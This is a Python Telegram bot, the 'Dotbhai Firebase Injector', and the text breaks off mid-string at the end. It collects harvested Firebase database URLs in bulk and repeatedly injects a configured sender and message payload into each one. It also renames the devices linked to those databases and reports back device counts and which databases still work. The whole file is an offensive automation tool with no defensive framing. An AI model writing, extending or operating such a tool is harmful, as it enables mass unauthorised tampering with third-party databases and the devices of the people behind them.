import asyncio
import io
import logging
import time

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters,
)

from config import (
    BOT_TOKEN, OWNER_ID, INJECT_INTERVAL, REPORT_INTERVAL, MAX_FILE_MB,
)
from firebase_ops import (
    FirebaseClient, extract_firebase_urls, extract_urls_from_bytes, make_pin_payload,
)
from mongo_db import (
    init_mongo, get_settings, update_settings_with_history,
    list_history, restore_history, bulk_add_databases,
    list_databases, update_db_stats, remove_dead_databases, clear_databases,
    count_databases,
)

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("dotbhai-bot")

fb = FirebaseClient()

_loop_running = False
_loop_task: asyncio.Task | None = None
_loop_lock = asyncio.Lock()


def is_owner(update: Update) -> bool:
    return OWNER_ID == 0 or update.effective_user.id == OWNER_ID


def short(url: str) -> str:
    return url.replace("https://", "").split(".")[0][:24]


def main_menu_kb():
    kb = [
        [InlineKeyboardButton("▶️ Start Auto Loop", callback_data="loop_start"),
         InlineKeyboardButton("⏹ Stop Loop", callback_data="loop_stop")],
        [InlineKeyboardButton("🚀 Run Once Now", callback_data="run_once")],
        [InlineKeyboardButton("📋 My DBs", callback_data="list_dbs"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("📤 Send Report Now", callback_data="report_now")],
        [InlineKeyboardButton("✏️ Set Device Name", callback_data="set_name"),
         InlineKeyboardButton("✏️ Set Sender", callback_data="set_sender")],
        [InlineKeyboardButton("✏️ Set Message", callback_data="set_msg"),
         InlineKeyboardButton("⏱ Set Interval", callback_data="set_interval")],
        [InlineKeyboardButton("📜 History", callback_data="history"),
         InlineKeyboardButton("❌ Cancel Change", callback_data="cancel_change")],
        [InlineKeyboardButton("🧹 Prune Dead DBs", callback_data="prune"),
         InlineKeyboardButton("🗑 Clear All DBs", callback_data="clear_dbs")],
    ]
    return InlineKeyboardMarkup(kb)


def cancel_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("❌ Cancel Change", callback_data="cancel_change")]
    ])


async def safe_send_text(bot, chat_id: int, text: str):
    for i in range(0, len(text), 4000):
        try:
            await bot.send_message(chat_id, text[i:i + 4000])
            await asyncio.sleep(0.05)
        except Exception as e:
            log.warning("safe_send_text: %s", e)


async def inject_all_once(notify_dead: bool = False, app=None, only_new_urls: list[str] | None = None):
    dbs = await list_databases(working_only=False)
    if only_new_urls:
        url_set = set(only_new_urls)
        dbs = [d for d in dbs if d["url"] in url_set]
    if not dbs:
        return "No databases to process."

    s = await get_settings()
    payload = make_pin_payload(s["sender"], s["message"])
    new_name = s["device_name"]

    total_devices = 0
    total_success = 0
    lines = []

    sem_db = asyncio.Semaphore(6)

    async def handle_db(db):
        nonlocal total_devices, total_success
        url = db["url"]
        auth = db.get("auth")
        async with sem_db:
            try:
                r = await fb.process_db(url, auth, payload, new_name)
            except Exception as e:
                r = {"ok": False, "devices": 0, "success": 0, "stats": None, "err": str(e)}

        if not r["ok"]:
            await update_db_stats(url, {}, True)
            lines.append(f"• {short(url)} — ⚠ unreachable (kept)")
        else:
            total_devices += r["devices"]
            total_success += r["success"]
            st = r.get("stats") or {}
            await update_db_stats(url, st, True)
            lines.append(
                f"• {short(url)} — {r['success']}/{r['devices']} "
                f"(T:{st.get('total', 0)} O:{st.get('online', 0)} F:{st.get('offline', 0)})"
            )

    for i in range(0, len(dbs), 6):
        batch = dbs[i:i + 6]
        await asyncio.gather(*(handle_db(db) for db in batch))
        await asyncio.sleep(0)

    return (
        f"✅ Cycle done — {total_success}/{total_devices} devices updated\n"
        + "\n".join(lines)
    )


async def auto_loop(app):
    global _loop_running
    while _loop_running:
        start_ts = time.time()
        try:
            rep = await inject_all_once(notify_dead=False, app=app)
            log.info("Loop report:\n%s", rep[:1200])
        except Exception as e:
            log.exception("Loop error: %s", e)
        try:
            interval = int((await get_settings()).get("interval", INJECT_INTERVAL))
        except Exception:
            interval = INJECT_INTERVAL
        elapsed = time.time() - start_ts
        sleep_for = max(5, interval - elapsed)
        await asyncio.sleep(sleep_for)


async def build_report_text() -> str:
    dbs = await list_databases(working_only=True)
    lines = []
    for db in dbs:
        url = db["url"]
        st = db.get("stats") or {}
        if not st or "total" not in st:
            st = await fb.fetch_stats(url, db.get("auth")) or {}
            await update_db_stats(url, st, True)
        total = st.get("total", 0)
        online = st.get("online", 0)
        offline = st.get("offline", 0)
        if total == 0:
            continue
        lines.append(
            f"TOTAL DEVICE - {total} | ONLINE - {online} | OFFLINE - {offline} \n{url}"
        )
    return "\n\n".join(lines) if lines else "No working Firebase DBs yet.\n"


async def send_report_doc(app, chat_id: int, caption: str):
    text = await build_report_text()
    bio = io.BytesIO(text.encode("utf-8"))
    bio.name = "working_firebases.txt"
    await app.bot.send_document(chat_id=chat_id, document=bio, caption=caption)


async def hourly_report_loop(app):
    while True:
        try:
            await asyncio.sleep(REPORT_INTERVAL)
            if OWNER_ID:
                await send_report_doc(app, OWNER_ID, "📦 Hourly Working Firebase Report")
                log.info("Hourly report sent")
        except asyncio.CancelledError:
            break
        except Exception as e:
            log.exception("Report loop error: %s", e)


async def add_urls_async(urls):
    if not urls:
        return 0, 0
    added = 0
    for i in range(0, len(urls), 500):
        chunk = urls[i:i + 500]
        try:
            added += await bulk_add_databases(chunk)
        except Exception as e:
            log.exception("bulk_add error: %s", e)
        await asyncio.sleep(0)
    return added, max(0, len(urls) - added)


async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    try:
        s = await get_settings()
        count = await count_databases()
        text = (
            "🤖 <b>Dotbhai Firebase Injector v6.5</b>\n\n"
            "Send me:\n"
            "• Bulk Firebase URLs (auto-added + auto-injected)\n"
            "• .txt or .zip file with URLs\n\n"
            f"Saved DBs: <b>{count}</b>\n"
            f"Loop interval: <b>{s['interval']}s</b> (Auto-loop ON)\n"
            f"Hourly report: <b>{REPORT_INTERVAL // 60} min</b>\n"
            "Fast read: /clients + all message paths auto-probed.\n"
            "History saved. Cancel anytime."
        )
        await update.message.reply_text(text, reply_markup=main_menu_kb(), parse_mode="HTML")
    except Exception as e:
        log.exception("start error: %s", e)


async def handle_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    try:
        text = update.message.text or ""
        mode = ctx.user_data.get("pending")

        if mode == "set_name":
            await update_settings_with_history({"device_name": text.strip()})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Device name updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_sender":
            await update_settings_with_history({"sender": text.strip()})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Sender updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_msg":
            await update_settings_with_history({"message": text})
            ctx.user_data.pop("pending", None)
            return await update.message.reply_text(
                "✅ Message updated (old saved in history).", reply_markup=main_menu_kb()
            )
        if mode == "set_interval":
            try:
                n = int(text.strip())
                if n < 10:
                    raise ValueError
                await update_settings_with_history({"interval": n})
                ctx.user_data.pop("pending", None)
                return await update.message.reply_text(
                    f"✅ Interval set to {n}s.", reply_markup=main_menu_kb()
                )
            except Exception:
                return await update.message.reply_text(
                    "Send a number >= 10.", reply_markup=cancel_kb()
                )

        urls = extract_firebase_urls(text)
        if not urls:
            return await update.message.reply_text("No Firebase URLs found.")

        msg = await update.message.reply_text(f"⏳ Processing {len(urls)} URL(s)...")
        added, skipped = await add_urls_async(urls)
        total = await count_databases()
        await msg.edit_text(
            f"✅ Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
            f"Total DBs in MongoDB: {total}\n"
            f"🚀 Auto-injecting into new DBs..."
        )
        if added > 0:
            async def _bg_inject():
                try:
                    report = await inject_all_once(
                        notify_dead=False, app=ctx.application, only_new_urls=urls
                    )
                    await safe_send_text(ctx.application.bot, update.message.chat_id, report[:4000])
                except Exception as e:
                    log.exception("bg inject error: %s", e)
            asyncio.create_task(_bg_inject())
    except Exception as e:
        log.exception("handle_text error: %s", e)
        try:
            await update.message.reply_text(f"❌ Error: {e}")
        except Exception:
            pass


async def handle_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update):
        return
    try:
        doc = update.message.document
        if not doc:
            return
        size_mb = (doc.file_size or 0) / (1024 * 1024)
        if size_mb > MAX_FILE_MB:
            return await update.message.reply_text(
                f"File too big ({size_mb:.1f} MB > {MAX_FILE_MB} MB)."
            )
        fn = (doc.file_name or "").lower()
        if not (fn.endswith(".zip") or fn.endswith(".txt")):
            return await update.message.reply_text("Send .txt or .zip only.")

        msg = await update.message.reply_text(f"⏳ Reading {doc.file_name}...")
        f = await doc.get_file()
        data = await f.download_as_bytearray()
        urls = extract_urls_from_bytes(bytes(data), doc.file_name or "")
        if not urls:
            return await msg.edit_text("No Firebase URLs found in file.")

        added, skipped = await add_urls_async(urls)
        total = await count_databases()
        await msg.edit_text(
            f"📄 <b>{doc.file_name}</b> scanned.\n"
            f"Found {len(urls)} URLs | Added {added} new | Dups {skipped}\n"
            f"Total DBs: {total}\n"
            f"🚀 Auto-injecting into new DBs...",
            parse_mode="HTML",
        )
        if added > 0:
            async def _bg_inject_doc():
                try:
                    report = await inject_all_once(
                        notify_dead=False, app=ctx.application, only_new_urls=urls
                    )
                    await safe_send_text(ctx.application.bot, update.message.chat_id, report[:4000])
                except Exception as e:
                    log.exception("bg inject doc error: %s", e)
            asyncio.create_task(_bg_inject_doc())
    except Exception as e:
        log.exception("handle_document error: %s", e)
        try:
            await update.message.reply_text(f"❌ Error: {e}")
        except Exception:
            pass


async def button(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    global _loop_running, _loop_task
    if not is_owner(update):
        return
    q = update.callback_query
    await q.answer()
    data = q.data

    try:
        if data == "loop_start":
            async with _loop_lock:
                if _loop_running:
                    return await q.message.reply_text("⚠️ Loop already running.")
                _loop_running = True
                _loop_task = asyncio.create_task(auto_loop(ctx.application))
            await q.edit_message_text("▶️ Auto loop started.", reply_markup=main_menu_kb())
            return

        if data == "loop_stop":
            async with _loop_lock:
                if not _loop_running:
                    return await q.message.reply_text("Loop not running.")
                _loop_running = False
                if _loop_task and not _loop_task.done():
                    _loop_task.cancel()
                    _loop_task = None
            await q.edit_message_text("⏹ Loop stopped.", reply_markup=main_menu_kb())
            return

        if data == "run_once":
            await q.edit_message_text("⏳ Running injection once...", reply_markup=main_menu_kb())
            async def _bg_run():
                report = await inject_all_once(notify_dead=False, app=ctx.application)
                await safe_send_text(ctx.application.bot, q.message.chat_id, report[:4000])
            asyncio.create_task(_bg_run())
            return

        if data == "list_dbs":
            dbs = await list_databases(working_only=False)
            if not dbs:
                return await q.message.reply_text("No DBs saved.")
            lines = []
            for d in dbs[:200]:
                st = d.get("stats") or {}
                tot = st.get("total", 0)
                onl = st.get("online", 0)
                off = st.get("offline", 0)
                icon = "
